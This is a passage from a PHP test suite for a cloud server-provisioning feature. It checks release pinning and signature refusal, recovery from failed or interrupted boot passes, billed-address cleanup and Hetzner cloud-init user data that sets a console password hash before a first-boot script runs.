		&& $lprov->get('cvp_kept_address_ids') === '751,752', 'let go of for a row deleted with its node: the provider is told, the row left alone');
	SrpProvision::$driver = new SrpCarryDriver();
	SrpProvision::let_go_of_kept_addresses($lprov);
	$lprov->load();
	check(SrpProvision::$driver->let_go === array(array('751', '752')) && $lprov->get('cvp_kept_address_ids') === null
		&& $lprov->get('cvp_instance_ip') === null, 'let go of for a live row: none left billed, and the row says so');
	check(!$lprov->can_dismiss() || $lprov->get('cvp_kept_address_ids') === null, 'and one still holding them cannot be dismissed');
	$lprov->set('cvp_kept_address_ids', '753');
	$lprov->set('cvp_status', 'failed');
	check(in_array('addresses are kept in the cloud account for its next server, and are billed until it is made or its node is removed', $lprov->dismiss_blockers(), true),
		'a row still holding kept addresses names them as why it cannot be dismissed');
}

// ---------------------------------------------------------------------------
section('Passing failures: a release not served yet, a pass that stopped part-way');

SiteRolloutPayload::$release_pin = function (string $stream, string $version) {
	throw new RuntimeException('The release at https://releases.example could not be found (HTTP 404).');
};
SrpProvision::$driver = new SrpFakeDriver();
$tprov = srp_provision('trans');
$moved = (new SrpPipeline())->ready($tprov);
$tprov->load();
check($moved === 0 && $tprov->get('cvp_status') === 'ready' && strpos((string)$tprov->get('cvp_error'), 'Transient') === 0
	&& SrpProvision::$driver->created === array(), 'a release the stream cannot serve yet is tried again next pass, nothing made (review B5)',
	(string)$tprov->get('cvp_error'));
SiteRolloutPayload::$release_pin = function (string $stream, string $version) {
	return array('https://releases.example/static_files/joinery-core-' . ($version ?: '0.0.1') . '.tar.gz', str_repeat('5e', 32));
};

// ---------------------------------------------------------------------------
section('A release nobody signed is not handed to a server');

$static = PathHelper::getSiteRoot() . '/static_files';
if (!is_dir($static) || !is_writable($static)) {
	harness_skip('an unsigned archive in this node\'s own static_files', 'this account cannot write ' . $static);
} else {
	$put = 'joinery-core-pin-test-' . bin2hex(random_bytes(4)) . '.tar.gz';
	harness_defer(function () use ($static, $put) { @unlink($static . '/' . $put); });
	$pin_lab = harness_scratch_dir('srp_pin');
	mkdir($pin_lab . '/public_html');
	file_put_contents($pin_lab . '/public_html/VERSION', "0.0.9999999\n");
	exec('tar -czf ' . escapeshellarg($static . '/' . $put) . ' -C ' . escapeshellarg($pin_lab) . ' .');
	$own = 'https://' . preg_replace('#^https?://#', '', rtrim((string)Globalvars::get_instance()->get_setting('webDir'), '/'));
	$seam = SiteRolloutPayload::$release_pin;
	SiteRolloutPayload::$release_pin = null;
	// Its row is never committed: nothing else on this site sees such a release.
	$pin_db = DbConnector::get_instance()->get_db_link();
	$pin_db->beginTransaction();
	$said = '';
	$pinned = null;
	try {
		$row = new Upgrade(NULL);
		$row->set('upg_major_version', 0);
		$row->set('upg_minor_version', 0);
		$row->set('upg_patch_version', 9999999);
		$row->set('upg_name', $put);
		$row->save();
		$pinned = SiteRolloutPayload::pinRelease($own, '0.0.9999999');
	} catch (RuntimeException $e) {
		$said = $e->getMessage();
	} finally {
		$pin_db->rollBack();
		SiteRolloutPayload::$release_pin = $seam;
	}
	check($pinned === null && strpos($said, 'not one this site trusts') !== false, 'the pin refuses it and says why', $said . json_encode($pinned));
}

// The server was made and named on the row, and the pass stopped before the run took it.
$sprov = srp_provision('stop', array('cvp_status' => 'booting', 'cvp_instance_id' => 'srp-1', 'cvp_instance_ip' => '198.51.100.71'));
$srun = SiteRolloutPayload::openRun($sprov, null);
harness_register_model('ServerRollout', $srun->key);
(new ServerRolloutRunner())->firstBootOptionsFor($srun, SrpProvision::$driver, 'test-east');
$sprov->load();
(new SrpPipeline())->booting($sprov);
$srun->load();
$sprov->load();
check((string)$srun->get('sro_status') === 'booting' && (string)$srun->get('sro_instance_id') === 'srp-1'
	&& $sprov->get('cvp_status') === 'installing', 'the next pass gives the run its server and carries on (review B6)',
	$sprov->get('cvp_status') . ' / ' . $srun->get('sro_status') . ' / ' . $sprov->get('cvp_error'));
$snode = new ManagedNode((int)$sprov->get('cvp_mgn_managed_node_id'), TRUE);
if ($snode->key) {
	harness_register_row('mgn_managed_nodes', 'mgn_managed_node_id', (int)$snode->key);
	$snode_host = (int)$snode->get('mgn_mgh_managed_host_id');
	if ($snode_host) {
		harness_register_row('mgh_managed_hosts', 'mgh_managed_host_id', $snode_host);
	}
}

// A boot poll the provider refuses: the server installs itself regardless.
$runner = new ServerRolloutRunner();
$poll = new ReflectionMethod('ServerRolloutRunner', 'handleBooting');
$vprov = srp_provision('revoke');
$vrun = SiteRolloutPayload::openRun($vprov, null);
harness_register_model('ServerRollout', $vrun->key);
$runner->firstBootOptionsFor($vrun, SrpProvision::$driver, 'test-east');
$runner->attachServer($vrun, array('id' => 'srp-1', 'ip' => '198.51.100.71', 'ipv6' => ''));
// The provision names no usable account (a grant revoked while it boots),
// so the payload's driver cannot be had to ask about the server.
$said = $poll->invoke($runner, $vrun);
$vrun->load();
check((string)$vrun->get('sro_status') === 'provisioning' && strpos((string)$vrun->get('sro_error'), 'waiting for its report') !== false,
	'a boot poll that cannot be made does not fail a server the feature made: it waits for the report (review B7)', $said);

// A first boot that stopped before it reported in (the release's hash did
// not match): the server is up, so it gets its node, failed, and Retry
// Install on that node is offered (live check B4).
$fprov = srp_provision('earlyfail', array('cvp_status' => 'booting', 'cvp_instance_id' => 'srp-1', 'cvp_instance_ip' => '198.51.100.71'));
$frun = SiteRolloutPayload::openRun($fprov, null);
harness_register_model('ServerRollout', $frun->key);
$runner->firstBootOptionsFor($frun, SrpProvision::$driver, 'test-east');
$runner->attachServer($frun, array('id' => 'srp-1', 'ip' => '198.51.100.71', 'ipv6' => ''));
$frun->load();
$frun->failIfLive('first-boot: ERROR: the release is not the one the management node pinned (sha256 mismatch)');
$fprov->load();
(new SrpPipeline())->booting($fprov);
$fprov->load();
$fnode = new ManagedNode((int)$fprov->get('cvp_mgn_managed_node_id'), TRUE);
if ($fnode->key) {
	harness_register_row('mgn_managed_nodes', 'mgn_managed_node_id', (int)$fnode->key);
	if ((int)$fnode->get('mgn_mgh_managed_host_id')) {
		harness_register_row('mgh_managed_hosts', 'mgh_managed_host_id', (int)$fnode->get('mgn_mgh_managed_host_id'));
	}
}
check($fprov->get('cvp_status') === 'failed' && $fnode->key && $fnode->get('mgn_install_state') === 'install_failed'
	&& strpos((string)$fprov->get('cvp_error'), 'sha256 mismatch') !== false,
	'a first boot that stops before it reports leaves a failed node, not a provision with no node (live check B4)',
	$fprov->get('cvp_status') . ' / node ' . (int)$fnode->key . ' / ' . $fprov->get('cvp_error'));
check($fprov->retry_setup_refusal() !== '', 'and Retry setup is not offered for it: Retry Install on its node is');
$retried = '';
try {
	$retried = SrpProvision::retry_install($fprov, 0);
} catch (Exception $e) {
	$retried = 'refused: ' . $e->getMessage();
}
$fprov->load();
check(strpos($retried, 'refused') !== 0 && $fprov->get('cvp_status') === 'installing', 'Retry Install on that node starts the install again', $retried);

// The same stop with no running server to name: the provision fails alone.
class SrpGoneDriver extends SrpFakeDriver {
	public function getInstance(string $id): array { return array('id' => $id, 'status' => 'offline', 'ip' => '', 'ipv6' => ''); }
}
SrpProvision::$driver = new SrpGoneDriver();
$gprov = srp_provision('earlygone', array('cvp_status' => 'booting', 'cvp_instance_id' => 'srp-1', 'cvp_instance_ip' => '198.51.100.71'));
$grun = SiteRolloutPayload::openRun($gprov, null);
harness_register_model('ServerRollout', $grun->key);
$runner->firstBootOptionsFor($grun, SrpProvision::$driver, 'test-east');
$runner->attachServer($grun, array('id' => 'srp-1', 'ip' => '198.51.100.71', 'ipv6' => ''));
$grun->load();
$grun->failIfLive('first-boot: ERROR: stopped');
$gprov->load();
(new SrpPipeline())->booting($gprov);
$gprov->load();
check($gprov->get('cvp_status') === 'failed' && !(int)$gprov->get('cvp_mgn_managed_node_id'),
	'with the server not running, the provision fails without a node', $gprov->get('cvp_status') . ' / ' . $gprov->get('cvp_error'));

// A pass that cannot ask the provider waits, failed run or not, so the
// pass that can still makes the failed node (review round 5 F1, F2).
class SrpBusyDriver extends SrpFakeDriver {
	public $busy = true;
	public function getInstance(string $id): array {
		if ($this->busy) {
			throw new CloudComputeException('Service Unavailable', 503);
		}
		return parent::getInstance($id);
	}
}
$busy = new SrpBusyDriver();
SrpProvision::$driver = $busy;
$bprov = srp_provision('earlybusy', array('cvp_status' => 'booting', 'cvp_instance_id' => 'srp-1', 'cvp_instance_ip' => '198.51.100.71'));
$brun = SiteRolloutPayload::openRun($bprov, null);
harness_register_model('ServerRollout', $brun->key);
$runner->firstBootOptionsFor($brun, SrpProvision::$driver, 'test-east');
$runner->attachServer($brun, array('id' => 'srp-1', 'ip' => '198.51.100.71', 'ipv6' => ''));
$brun->load();
$brun->failIfLive('first-boot: ERROR: stopped');
$bprov->load();
SrpProvision::$driver = null;
$said = (new SrpPipeline())->booting($bprov);
$bprov->load();
check($said === 0 && $bprov->get('cvp_status') === 'booting', 'a failed run on a pass with no driver waits, neither parked nor failed',
	$said . ' / ' . $bprov->get('cvp_status'));
SrpProvision::$driver = $busy;
$said = (new SrpPipeline())->booting($bprov);
$bprov->load();
check($said === 0 && $bprov->get('cvp_status') === 'booting' && !(int)$bprov->get('cvp_mgn_managed_node_id'),
	'a failed run and a 503 from the provider waits a pass', $said . ' / ' . $bprov->get('cvp_status') . ' / ' . $bprov->get('cvp_error'));
$busy->busy = false;
(new SrpPipeline())->booting($bprov);
$bprov->load();
$bnode = new ManagedNode((int)$bprov->get('cvp_mgn_managed_node_id'), TRUE);
if ($bnode->key) {
	harness_register_row('mgn_managed_nodes', 'mgn_managed_node_id', (int)$bnode->key);
	if ((int)$bnode->get('mgn_mgh_managed_host_id')) {
		harness_register_row('mgh_managed_hosts', 'mgh_managed_host_id', (int)$bnode->get('mgn_mgh_managed_host_id'));
	}
}
check($bprov->get('cvp_status') === 'failed' && $bnode->key && $bnode->get('mgn_install_state') === 'install_failed',
	'and the next pass makes the failed node', $bprov->get('cvp_status') . ' / node ' . (int)$bnode->key);
SrpProvision::$driver = new SrpFakeDriver();


$eprov = srp_provision('ends');
$erun = SiteRolloutPayload::openRun($eprov, 'Jy-another');
harness_register_model('ServerRollout', $erun->key);
$eprov->load();
$eprov->fail('test failure');
$erun->load();
check((string)$erun->get('sro_status') === 'failed' && !$erun->holdsSecret(), 'its run fails and the password it held is erased');

// ---------------------------------------------------------------------------
section('Hetzner: the console password first, then the script');

$mixed = new ReflectionMethod('HetznerComputeDriver', 'consoleUserData');
$ud = $mixed->invoke(null, 'Aa1!console', "#!/usr/bin/env bash\necho first-boot\n");
preg_match('/^    content: ([A-Za-z0-9+\/=]+)$/m', $ud, $m);
check(strpos($ud, '#cloud-config') === 0 && base64_decode($m[1] ?? '') === "#!/usr/bin/env bash\necho first-boot\n",
	'the script travels whole, written out by write_files');
$pw = strpos($ud, '[usermod, -p,');
$go = strpos($ud, '[bash, ' . HetznerComputeDriver::FIRST_BOOT_PATH . ']');
check($pw !== false && $go !== false && $pw < $go && strpos($ud, 'Aa1!console') === false,
	'runcmd sets the password, only as its hash, before it runs the script: the console opens the server for the whole install (review B8)');
check(strpos($ud, 'PermitRootLogin') === false && strpos($ud, 'ssh_pwauth') === false, 'and nothing about SSH: the script decides that');
$plain = $mixed->invoke(null, 'Aa1!console');
check(strpos($plain, 'write_files') === false && strpos($plain, '[bash,') === false && strpos($plain, 'PermitRootLogin') === false,
	'a password with no script sets the console password only');

harness_finish();
